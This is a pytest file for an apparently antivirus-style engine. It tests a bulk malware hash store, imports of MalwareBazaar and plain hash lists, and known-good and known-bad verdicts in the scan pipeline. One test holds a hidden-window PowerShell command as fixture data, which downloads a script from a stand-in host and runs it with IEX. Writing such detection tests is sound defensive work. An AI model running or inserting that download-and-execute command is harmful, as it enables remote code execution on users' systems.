"""Bulk hash store (engine/hashstore.py) and its SignatureDB / pipeline hook."""
from __future__ import annotations

import hashlib
import io
import zipfile

import pytest

from aegis.config import Settings
from aegis.engine import hashstore, pipeline
from aegis.engine.signatures import KNOWN_GOOD, SignatureDB
from aegis.models import Verdict

PAYLOAD = b"aegis hash store test payload: harmless bytes\n" * 3
SHA = hashlib.sha256(PAYLOAD).hexdigest()


@pytest.fixture
def store(tmp_path):
    s = hashstore.HashStore(tmp_path / "h.sqlite")
    yield s
    s.close()


@pytest.fixture
def env(tmp_path, monkeypatch):
    monkeypatch.setenv("AEGIS_DATA_DIR", str(tmp_path / "userdata"))
    return Settings(tmp_path / "settings.json")


def test_add_lookup_count(store):
    assert store.add_many([(SHA, "Test.Bad"), ("nothex", "x"), ("ab" * 31, "short")], kind="bad") == 1
    assert store.lookup(SHA) == ("bad", "Test.Bad")
    assert store.lookup(SHA.upper().lower()) == ("bad", "Test.Bad")
    assert store.lookup("0" * 64) is None and store.lookup("zz") is None
    assert store.count() == 1 and store.count("good") == 0


def test_good_never_overrides_bad(store):
    store.add_many([(SHA, "Bad")], kind="bad")
    store.add_many([(SHA, "")], kind="good")
    assert store.lookup(SHA)[0] == "bad"
    other = "1" * 64
    store.add_many([(other, "")], kind="good")
    store.add_many([(other, "NowBad")], kind="bad")
    assert store.lookup(other) == ("bad", "NowBad")
    with pytest.raises(ValueError):
        store.add_many([], kind="weird")
    assert store.remove(other) and store.lookup(other) is None


def test_import_malwarebazaar_csv(tmp_path, store):
    csv_text = (
        '################################################################\n'
        '# MalwareBazaar full data dump (CSV)                             #\n'
        '################################################################\n'
        '# "first_seen_utc","sha256_hash","md5_hash","sha1_hash","reporter","file_name","file_type_guess",'
        '"mime_type","signature","clamav","vtpercent","imphash","ssdeep","tlsh"\n'
        f'"2024-01-01 00:00:00", "{SHA}", "{"a" * 32}", "{"b" * 40}", "x", "f.exe", "exe", "app", "AgentTesla", '
        '"n/a", "n/a", "n/a", "n/a", "n/a"\n'
        f'"2024-01-01 00:00:01", "{"2" * 64}", "{"a" * 32}", "{"b" * 40}", "x", "g.exe", "exe", "app", "n/a", '
        '"n/a", "n/a", "n/a", "n/a", "n/a"\n'
        '# end\n')
    p = tmp_path / "full.csv"
    p.write_text(csv_text)
    assert hashstore.import_hash_list(p, store=store) == 2
    assert store.lookup(SHA) == ("bad", "AgentTesla")
    assert store.lookup("2" * 64) == ("bad", "Known-Malware")


def test_import_txt_and_zip(tmp_path, store):
    txt = f"# comment\n{SHA} Some.Name\n\n{'3' * 64}\ngarbage line\n"
    (tmp_path / "list.txt").write_text(txt)
    assert hashstore.import_hash_list(tmp_path / "list.txt", store=store) == 2
    assert store.lookup(SHA) == ("bad", "Some.Name")
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("recent.txt", f"{'4' * 64}\n")
        zf.writestr("ignored.bin", b"\0" * 10)
    (tmp_path / "recent.zip").write_bytes(b.getvalue())
    assert hashstore.import_hash_list(tmp_path / "recent.zip", store=store, kind="good") == 1
    assert store.lookup("4" * 64) == ("good", "")


def test_signaturedb_bad_hit_and_good_short_circuit(tmp_path, store):
    store.add_many([(SHA, "Test.Bad")], kind="bad")
    good = b"a known good file"
    store.add_many([(hashlib.sha256(good).hexdigest(), "")], kind="good")
    db = SignatureDB(include_user=False, hashstore=store)
    r = db.match(PAYLOAD)
    assert r.hit and r.detail == "malware/Test.Bad" and "known-malware hash list" in r.reasons[0]
    r = db.match(good)
    assert not r.hit and r.detail == KNOWN_GOOD
    assert not db.match(b"unknown").hit and db.match(b"unknown").detail == ""


def test_known_good_skips_heuristics_in_pipeline(tmp_path, env, store):
    # a script that heuristics alone would score high
    text = b"powershell -w hidden IEX (New-Object Net.WebClient).DownloadString('http://x.example/a')\n"
    store.add_many([(hashlib.sha256(text).hexdigest(), "")], kind="good")
    p = tmp_path / "admin.ps1"
    p.write_bytes(text)
    f = pipeline.analyze_file(p, env, SignatureDB(include_user=False, hashstore=store))
    assert f.verdict is Verdict.CLEAN and f.reasons == ["File is in the known-good hash list"]
    assert "heuristic" not in f.layers


def test_bad_hash_in_pipeline_and_in_archive(tmp_path, env, store):
    store.add_many([(SHA, "Test.Bad")], kind="bad")
    db = SignatureDB(include_user=False, hashstore=store)
    p = tmp_path / "x.bin"
    p.write_bytes(PAYLOAD)
    f = pipeline.analyze_file(p, env, db)
    assert f.verdict is Verdict.MALICIOUS and f.threat_name == "Test.Bad"
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("in/x.bin", PAYLOAD)
    z = tmp_path / "x.zip"
    z.write_bytes(b.getvalue())
    f = pipeline.analyze_file(z, env, db)
    assert f.verdict is Verdict.MALICIOUS and f.reasons[0].endswith("x.zip > in/x.bin")


def test_default_store_is_picked_up_once_created(tmp_path, env, monkeypatch):
    db = SignatureDB()  # user data dir from env -> store path inside it, file not there yet
    assert db.hashstore is None
    s = hashstore.HashStore(hashstore.default_path())
    s.add_many([(SHA, "Late.Bad")])
    s.close()
    db._store_checked = 0.0  # skip the 30 s re-check interval
    assert db.match(PAYLOAD).hit


def test_readonly_and_corrupt_store_do_not_break_scanning(tmp_path):
    bad = tmp_path / "corrupt.sqlite"
    bad.write_bytes(b"this is not sqlite" * 100)
    s = hashstore.HashStore(bad, readonly=True)
    assert s.lookup(SHA) is None
    db = SignatureDB(include_user=False, hashstore=s)
    assert not db.match(PAYLOAD).hit
